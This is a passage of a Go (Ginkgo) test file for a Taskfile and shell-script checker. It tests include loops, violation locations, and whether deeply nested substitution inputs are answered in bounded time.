			[]byte("version: '3'\nincludes:\n  a: a/Taskfile.yml\n  b: b/Taskfile.yml\n"), 0o600)).To(Succeed())
		Expect(os.Symlink(".", filepath.Join(dir, "a"))).To(Succeed())
		Expect(os.Symlink(".", filepath.Join(dir, "b"))).To(Succeed())
		done := make(chan []violation, 1)
		go func() { done <- CheckTaskfile(filepath.Join(dir, "Taskfile.yml")) }()
		var vs []violation
		Eventually(done).WithTimeout(testenv.Patience).Should(Receive(&vs), "the scan did not end")
		msgs := make([]string, len(vs))
		for i, v := range vs {
			msgs[i] = v.msg
		}
		Expect(msgs).To(ContainElement(ContainSubstring("distinct include contexts")))
	})

	It("violation reports the included file and line", func() {
		dir := GinkgoT().TempDir()
		Expect(os.MkdirAll(filepath.Join(dir, ".taskfiles"), 0o755)).To(Succeed())
		for name, body := range map[string]string{"Taskfile.yml": root, ".taskfiles/r.yml": bad} {
			Expect(os.WriteFile(filepath.Join(dir, name), []byte(body), 0o600)).To(Succeed())
		}
		vs := CheckTaskfile(filepath.Join(dir, "Taskfile.yml"))
		Expect(vs).To(HaveLen(1), "want one violation at .taskfiles/r.yml:6, got %v", vs)
		Expect(vs[0].file).To(Equal(filepath.Join(dir, ".taskfiles", "r.yml")))
		Expect(vs[0].line).To(Equal(6))
	})
})

// Input made to be slow: each must be answered, by a scan or a refusal. The
// rule tells the two apart, so a missing limit fails at any speed.
var _ = Describe("ScanTimeBound", func() {
	DescribeTable("odd input is answered in bounded time",
		func(text, rule string) {
			dir := workflowDir(map[string]string{"x.sh": text})
			done := make(chan []violation, 1)
			go func() {
				defer GinkgoRecover()
				done <- CheckScripts(dir)
			}()
			var vs []violation
			Eventually(done).Should(Receive(&vs), "no answer: the scan is unbounded")
			Expect(strings.Join(rulesOf(vs), ",")).To(Equal(rule))
		},
		Entry("templates and substitutions, nested", strings.Repeat("{{if .X}}$(", 200)+strings.Repeat("){{end}}", 200), "unreadable"),
		Entry("unclosed substitutions, nested", strings.Repeat("$( < ", 1600), "unreadable"),
		Entry("cases, nested", strings.Repeat("$(case x in ", 400), "unreadable"),
		Entry("heredocs, nested", strings.Repeat("$(cat <<E-F\n", 800), "unreadable"),
		Entry("unclosed process substitutions", strings.Repeat("<( ", 11000), "unreadable"),
		Entry("unclosed substitutions after a backslash", strings.Repeat(`\$( `, 8000), "unreadable"),
		Entry("as many unclosed substitutions as are read", strings.Repeat("echo '$('\n", 100), ""),
		Entry("one unclosed substitution more", strings.Repeat("echo '$('\n", 101), "unreadable"),
		Entry("substitutions side by side", strings.Repeat("$(case x in a) b;; esac) ", 400), ""),
		Entry("unclosed templates", strings.Repeat("{{ ", 4000), ""),
		Entry("ordinary nesting", strings.Repeat("$(echo ", 8)+strings.Repeat(")", 8), ""),
	)
})
